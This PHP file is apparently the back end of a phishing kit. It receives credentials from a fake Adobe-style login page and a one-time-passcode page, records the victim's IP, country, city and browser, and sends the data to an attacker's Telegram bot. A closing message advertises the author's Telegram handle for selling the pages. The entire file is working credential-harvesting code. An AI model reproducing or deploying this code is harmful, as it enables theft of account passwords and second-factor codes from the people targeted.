<?php
include 'config.php';
header("Access-Control-Allow-Origin: *");
header("Access-Control-Allow-Headers: *");
error_reporting(0);

$ip = $_SERVER['REMOTE_ADDR'];
$response = file_get_contents("https://freeipapi.com/api/json/$ip");
$data = json_decode($response);
$country = $data->countryName;
$city = $data->cityName;
$useragent = $_SERVER['HTTP_USER_AGENT'];

function getBrowser() {
    $user_agent = $_SERVER['HTTP_USER_AGENT'];
    $browser = "Unknown";

    if (strpos($user_agent, 'MSIE') !== FALSE) {
        $browser = 'Internet Explorer';
    } elseif (strpos($user_agent, 'Firefox') !== FALSE) {
        $browser = 'Mozilla Firefox';
    } elseif (strpos($user_agent, 'Chrome') !== FALSE) {
        $browser = 'Google Chrome';
    } elseif (strpos($user_agent, 'Safari') !== FALSE) {
        $browser = 'Safari';
    } elseif (strpos($user_agent, 'Opera') !== FALSE) {
        $browser = 'Opera';
    }

    return $browser;
}

$browser = getBrowser();

if ($_SERVER["REQUEST_METHOD"] == "POST") {
    $message = '';
    
    // Case for login with email and password
    if (!empty($_POST['email']) && !empty($_POST['password'])) {
        $email = $_POST['email'];
        $password = $_POST['password'];
        $details = $_POST['detail'] ?? '';

        $message .= "|+++++++++++++++|Adobe logz|+++++++++++++++|\n";
        $message .= "|EMAIL     : ".$email."\n";
        $message .= "|PASSW     : ".$password."\n";
        $message .= "|Details   : ".$details."\n";
        $message .= "|+++++++++++++++|Information|+++++++++++++++|\n";
        $message .= "|Client IP: ".$ip."\n";
        $message .= "|Country   : ".$country."\n";
        $message .= "|City   : ".$city."\n";
        $message .= "|UserAgent : ".$useragent."\n";
        $message .= "|+++++++++++++++| Coded By Mr.0x |+++++++++++++++|\n";
        $message .= "|+++++++++++++++| @Mr0xBD |+++++++++++++++|\n";
        
    // Case for OTP with email
    } elseif (!empty($_POST['otp']) && !empty($_POST['email'])) {
        $otp = $_POST['otp'];
        $email = $_POST['email'];

        $message .= "|++++++++++++++++++++++|Odrive OTP|++++++++++++++++++++++|\n";
        $message .= "|EMAIL      : ".$email."\n";
        $message .= "|OTP        : ".$otp."\n";
        $message .= "|++++++++++++++++++++|Information|++++++++++++++++++++|\n";
        $message .= "|Client IP  : ".$ip."\n";
        $message .= "|Country    : ".$country."\n";
        $message .= "|City   : ".$city."\n";
        $message .= "|UserAgent  : ".$useragent."\n";
        $message .= "|+++++++++++++++| Coded By Mr.0x |+++++++++++++++|\n";
        $message .= "|+++++++++++++++| @Mr0xBD |+++++++++++++++|\n";
    }

    if ($message) {
        // API endpoint for sending messages to the bot
        $telegramApiEndpoint = "https://api.telegram.org/bot$botToken/sendMessage";
        
        // Data to be sent to the Telegram bot
        $data = [
            'chat_id' => $chatID,
            'text' => $message
        ];

        // Initialize cURL session
        $ch = curl_init($telegramApiEndpoint);

        // Set cURL options
        curl_setopt($ch, CURLOPT_POST, 1);
        curl_setopt($ch, CURLOPT_POSTFIELDS, $data);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);

        // Execute the cURL request
        $response = curl_exec($ch);

        // Check for errors
        if ($response === false) {
            $error = curl_error($ch);
            error_log("cURL Error: $error");
        }

        // Close cURL session
        curl_close($ch);
    }
} else {
    // Fallback message when no recognized POST data is present
    $jsonString = '{"key": "For Page and Link Contact Telegram: @Mr0xBD"}';

    // Decode JSON string into a PHP associative array
    $data = json_decode($jsonString, true);
    
    // Access the value of the "key" and echo it
    echo $data['key'];
}
?>
